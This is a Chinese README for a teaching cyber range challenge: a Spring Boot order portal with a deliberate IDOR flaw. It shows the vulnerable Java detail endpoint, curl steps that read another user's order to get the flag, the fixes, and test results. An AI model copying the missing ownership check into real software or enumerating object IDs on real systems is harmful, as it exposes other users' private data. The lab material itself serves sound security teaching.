# 越权 IDOR（Java · Spring Boot · Tomcat · H2）

> CNS-A 题强化版 · 组员1 靶场场景 #7 · `idor-java-spring`
>
> **教学靶场声明**：本场景故意只校验登录、不校验订单归属，存在水平越权（IDOR）。仅用于本地隔离环境中的网络安全教学与演练，禁止部署到公网或生产环境。

---

## 一、场景概览

| 项目 | 内容 |
|---|---|
| 场景 ID | `idor-java-spring` |
| 漏洞类别 | 越权访问 / 不安全的直接对象引用（IDOR），OWASP **A01:2025**，CWE-639 |
| 技术栈 | Java 17 · Spring Boot 3.3.5 · 内嵌 Tomcat 10.1.31 · H2 内存数据库 · Spring JDBC / Security Crypto |
| 难度 | ★★（medium） |
| 应用端口 | 容器内 `8080`；Compose 默认 `HOST_PORT=8080`，本次验证使用 `HOST_PORT=18007` |
| 容器形态 | **单容器**，无外部数据库服务；H2 在进程内存中启动时建表和灌种子 |
| 内存 / CPU 限制 | `768m` / `1.0`，`pids_limit: 256`，非 root 运行（uid/gid `10001`） |
| Flag 位置 | 运行时由入口脚本写入 `/app/flag`（权限 600），应用启动时读取并写入 Bob 的订单 1003 私有备注；Flag 不在页面或静态文件 |
| 通关校验 | `POST /verify`，入参 `{"flag":"..."}`，返回 `{"passed":true|false}` |
| 漏洞点 | `GET /api/orders/{id}` 只要求已登录，直接按主键查订单，未确认订单是否属于当前会话用户；Alice 修改路径中的编号即可读 Bob 的订单 |
| 修复对照 | 从服务端会话取当前用户，查询条件同时绑定 `order_id + user_id`，或在返回前校验资源归属；避免把对象主键当作授权凭据；对敏感字段按需裁剪 |

### 界面与截图

应用为虚构的企业服务门户 **云订单中心**：浅蓝白背景、白色圆角卡片、蓝色主按钮，中文业务界面。登录页显示演示账号；登录后只列出当前用户自己的订单，点击“查看详情”打开订单弹窗。

![云订单中心登录页](docs/evidence/01-login.png)

![Alice 登录后的订单列表](docs/evidence/02-alice-orders.png)

正常列表只包含 Alice 的两笔订单；通过直接修改详情接口的编号读取 Bob 的订单 1003（下图中的 Flag 为开发默认实例值）：

![通过 IDOR 读取 Bob 的订单详情](docs/evidence/03-idor-bob-order.png)

页面不显示题面、难度、分值、Hint、OWASP/CWE 标签、Flag 提交表单或“越权”等实现提示；Flag 提交与 Hint 由平台承载。自动化证据见 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)、[`docs/evidence/verification-report.md`](docs/evidence/verification-report.md)。

---

## 二、交付物清单

```text
challenges/idor-java-spring/
├── docker-compose.yml
├── Dockerfile
├── .dockerignore
├── .gitignore
├── meta.json
├── flag.txt
├── docker/entrypoint.sh
├── src/
│   ├── pom.xml
│   └── src/main/
│       ├── java/com/cnsrange/idor/
│       │   ├── IdorApplication.java
│       │   ├── bootstrap/DatabaseSeeder.java
│       │   ├── config/SecurityHeadersFilter.java
│       │   ├── controller/{AuthController,OrderController,PageController,HealthController,VerifyController}.java
│       │   ├── model/{LoginUser,OrderSummary,OrderDetail,OrderRecord}.java
│       │   ├── repository/OrderRepository.java
│       │   └── service/{AuthService,SessionService,FlagService}.java
│       └── resources/
│           ├── application.yml
│           ├── pages/{login.html,orders.html}
│           └── static/{style.css,app.js,favicon.svg}
├── scripts/smoke_test.py
├── docs/evidence/
│   ├── 01-login.png
│   ├── 02-alice-orders.png
│   ├── 03-idor-bob-order.png
│   ├── browser-check-output.txt
│   ├── smoke-test-output.txt
│   └── verification-report.md
└── README.md
```

`meta.json` 保留 `id=idor-java-spring`、`category=越权`、`owasp=A01:2025`、`appPort=8080`、`memoryLimit=768m`、`verifyPath=/verify`、`difficulty=medium`。

> 数据库采用自包含的嵌入式 H2，而不是独立 MySQL 容器；这样单容器、离线运行更稳定。项目“≥3 种中间件”仍由 Tomcat、Nginx、Redis、MySQL 等多种场景共同满足。

---

## 三、架构与启动流程

```text
宿主浏览器 ──HTTP 18007→8080──▶ Spring Boot（内嵌 Tomcat，非 root uid 10001）
                               ├─ /                      云订单中心登录页
                               ├─ POST /login            校验 BCrypt 哈希，建立 JSESSIONID 会话
                               ├─ GET  /orders           订单列表页
                               ├─ GET  /api/orders       仅返回当前用户的订单摘要
                               ├─ GET  /api/orders/{id}  只校验已登录 → 直接按 id 查询（漏洞点）
                               ├─ GET  /healthz          {"status":"UP","db":"UP"}
                               ├─ POST /verify           Flag 常量时间比对，只返回 passed
                               └─ H2 内存库 app_users / customer_orders
```

启动顺序：

1. entrypoint 从环境变量 `FLAG` 取值（未提供时读取镜像内开发回退 `flag.txt`），以非 root 用户写入 `/app/flag`（600），删除回退文件，`unset FLAG`。
2. Java 启动，`FlagService` 读取 `/app/flag` 到内存；`DatabaseSeeder` 创建 H2 表并写入 Alice、Bob 及 4 笔订单。
3. H2 启动时生成 Alice 的 BCrypt 口令哈希；Bob 的口令使用随机 UUID 组合哈希，不公开、不写日志。订单 1003 的备注才包含运行时 Flag。
4. 应用提供 8080 页面与接口；标题等静态资源不带 Flag。

---

## 四、快速开始

在场景目录执行（PowerShell）：

```powershell
$env:HOST_PORT = '18007'
docker compose -p cns-idor up -d --build
docker compose -p cns-idor ps
$env:HOST_PORT = $null
```

访问 <http://127.0.0.1:18007>。演示账号：**alice / alice123**。Bob 的随机口令不公开，只能通过 IDOR 漏洞访问其订单。默认开发 Flag 为 `flag{dev_idor_java_spring_2026}`。

```powershell
curl.exe -sS http://127.0.0.1:18007/healthz
# {"status":"UP","db":"UP"}
```

停止：`docker compose -p cns-idor down`。

---

## 五、接口契约

| 方法 | 路径 | 说明 |
|---|---|---|
| GET | `/` | 登录页；无效/登出提示通过 query 参数给出 |
| POST | `/login` | 表单 `username/password`；成功 302 → `/orders`，失败 302 → `/?error=1` |
| POST | `/logout` | 销毁会话并 302 → `/?error=loggedout` |
| GET | `/orders` | 需要登录的订单列表页；未登录重定向到首页 |
| GET | `/api/me` | 当前用户摘要；未登录 401 |
| GET | `/api/orders` | 当前用户订单列表，不返回备注等私有字段；未登录 401 |
| GET | `/api/orders/{id}` | 订单详情，**故意 IDOR**：只检查已登录，不检查归属 |
| GET | `/healthz` | 健康检查，含 H2 可用性 |
| POST | `/verify` | `{"flag":"..."}` → `{"passed":true|false}`；缺失/畸形/错误均 false |

订单 ID 为 1001–1004：1001/1002 属于 Alice，1003（含 Flag）/1004 属于 Bob。接口不提供 Bob 的可用口令或订单归属前端提示。

---

## 六、漏洞说明

`OrderController.detail()` 的登录校验是正确的，但随后直接执行：

```java
Optional<OrderRecord> found = orderRepository.findById(orderId);
if (found.isEmpty()) return 404;
return OrderDetail.from(found.get());   // 未校验 found.get().userId() == currentUser.id()
```

`/api/orders` 列表会按当前会话用户过滤，所以页面看起来只显示 Alice 自己的订单；但详情接口信任了用户传入的主键。攻击者只需改 URL 中的数字（遍历/猜测 1003/1004），就能越权读取 Bob 的客户名称、联系方式、金额和私有备注，备注中带有实例 Flag。

本场景的 SQL 全部使用 JDBC `?` 绑定，不包含 SQL 注入；登录失败也不会被 SQL 注入绕过。越权发生在已登录后的对象级授权缺失。

---

## 七、攻击步骤（已实测）

以默认验证端口 18007 为例：

```powershell
curl.exe -sS -c cookies.txt -d "username=alice&password=alice123" http://127.0.0.1:18007/login -o NUL
curl.exe -sS -b cookies.txt http://127.0.0.1:18007/api/orders
curl.exe -sS -b cookies.txt http://127.0.0.1:18007/api/orders/1001   # 自己的订单
curl.exe -sS -b cookies.txt http://127.0.0.1:18007/api/orders/1003   # Bob 的订单，返回含 FLAG 的 remark
```

预期第 3 条返回 Alice 自己的订单；第 4 条返回 `id=1003`、`orderNo=YD-2026-1003` 和带 `flag{dev_idor_java_spring_2026}` 的 `remark`。将提取的 Flag 提交：

```powershell
curl.exe -sS -X POST -H "Content-Type: application/json" -d "{\"flag\":\"flag{dev_idor_java_spring_2026}\"}" http://127.0.0.1:18007/verify
# {"passed":true}
```

不登录直接访问 `/api/orders` 或 `/api/orders/1003` 返回 401；`/orders` 未登录重定向登录页；已登录但订单不存在返回 404，非数字 id 返回 400。登出后旧 Cookie 失效。

---

## 八、修复对照

| 层面 | 不安全现状 | 修复建议 |
|---|---|---|
| 对象级授权 | 详情按主键查询后直接返回 | 先取当前会话用户，使用 `WHERE id = ? AND user_id = ?`，或在读取后严格校验 `order.userId == currentUser.id`；对象不属于当前用户时返回 404/403 |
| 列表与详情 | 列表过滤、详情不过滤，口径不一致 | 抽出统一授权查询方法，列表和详情共用同一策略；使用基于角色的策略对管理员放行 |
| 输入 | 只依赖路径数字 | 视为不可信输入；校验格式但不把格式校验当授权；记录异常的连续越权尝试并告警 |
| 会话 | JSESSIONID HttpOnly/SameSite=Lax | 保持登录态服务端校验；不要信任前端传入的用户 id/订单归属字段；登出/超时清理会话 |
| 隐私字段 | 详情把完整备注返回给错误用户 | 对响应 DTO 做字段裁剪；敏感备注按角色/所有权返回；不要把 Flag/密钥写入业务对象 |
| 测试 | 未覆盖跨用户对象访问 | 增加授权单元/集成测试：同用户可读、跨用户拒绝、未登录拒绝、修改/删除同理 |

修复验证思路：在 `detail()` 增加归属校验或改查询为按 `(id, currentUser.id)` 后，Alice 访问 1003 应得到 404/403；自己的 1001/1002 仍正常；Bob 本人应能读到 1003（本场景未提供其登录入口，可仅通过隔离测试或单元测试验证）。修复不应破坏列表和登录流程。

---

## 九、验证记录

测试环境：Windows 11 · Docker 29.10.2 · Docker Compose v5.8.1 · 镜像 `cns-range/idor-java-spring:latest`（约 471MB）· 容器 `cns-idor-app-1` · 宿主端口 `18007 → 8080` · 非 root `10001:10001` · `mem_limit=768m`、`pids_limit=256`、`no-new-privileges`。

冒烟测试（仅 Python 标准库）：

```powershell
python scripts\smoke_test.py --base-url http://127.0.0.1:18007 --expected-flag "flag{dev_idor_java_spring_2026}"
```

结果：**43/43 通过，退出码 0**，完整真实输出见 [`docs/evidence/smoke-test-output.txt`](docs/evidence/smoke-test-output.txt)。覆盖：

- `/healthz` 200/UP/H2 可用；首页、CSS、JS、favicon 可加载；页面不含 Flag、题目提示、Bob、1003、Flag 表单。
- 未登录访问 `/api/orders`、`/api/orders/1003`、`/orders`、`/api/me` 全部拒绝；直接访问 `/flag`、`/app/flag`、H2 控制台等均 404。
- 错误口令、SQL 注入式用户名的登录尝试均不建立会话；正确 `alice/alice123` 登录后返回 HttpOnly/SameSite=Lax JSESSIONID；登出会使旧 Cookie 失效。
- 正常列表只含 1001/1002，不返回 remark；Alice 可读自己的 1001；越权读 1003 的 `remark` 返回本实例 Flag；1004 也可被枚举；非数字 id 400、不存在 404、都无数据泄露。
- `/verify` 对错误、缺失、空值、非字符串、畸形 JSON 等全部返回 `{"passed":false}`；利用得到的 Flag 返回 `{"passed":true}` 且不回显；`GET /verify` 405。
- 漏洞利用后列表、自己的详情、登出、健康检查均保持正常。

更详细的启动/构建、浏览器检查、截图及接口矩阵见 [`docs/evidence/verification-report.md`](docs/evidence/verification-report.md)。当前主实例运行在 `18007` 且保持 `healthy`；H2 为内存库，重启即恢复初始种子。

---

## 十、边界说明与注意事项

1. **仅教学**：故意保留 IDOR；生产必须所有权校验。
2. **Bob 不可直接登录**：Bob 的随机口令和 BCrypt 哈希只在内存中，不从接口或日志返回；目标订单只能通过越权读取。
3. **数据库与重启**：H2 内存库不持久化，重启回到 4 笔种子订单与随机 Bob 口令；不需要数据库容器；因此单容器可独立运行。
4. **Flag 生命周期**：`FLAG` → entrypoint 写入 `/app/flag`（600）→ 启动时读入内存并写入订单 1003 的私有备注；不写日志、不放静态资源。`/verify` 通过内存中的期望值比较。
5. **内存与日志**：日志级别限制第三方输出；示例账号口令只用于本地演示，禁止用于真实系统。
6. **测试状态**：冒烟测试是只读业务操作，不修改订单；H2 在重启后重置，可重复运行。当前测试后容器保持健康并保留初始种子数据。
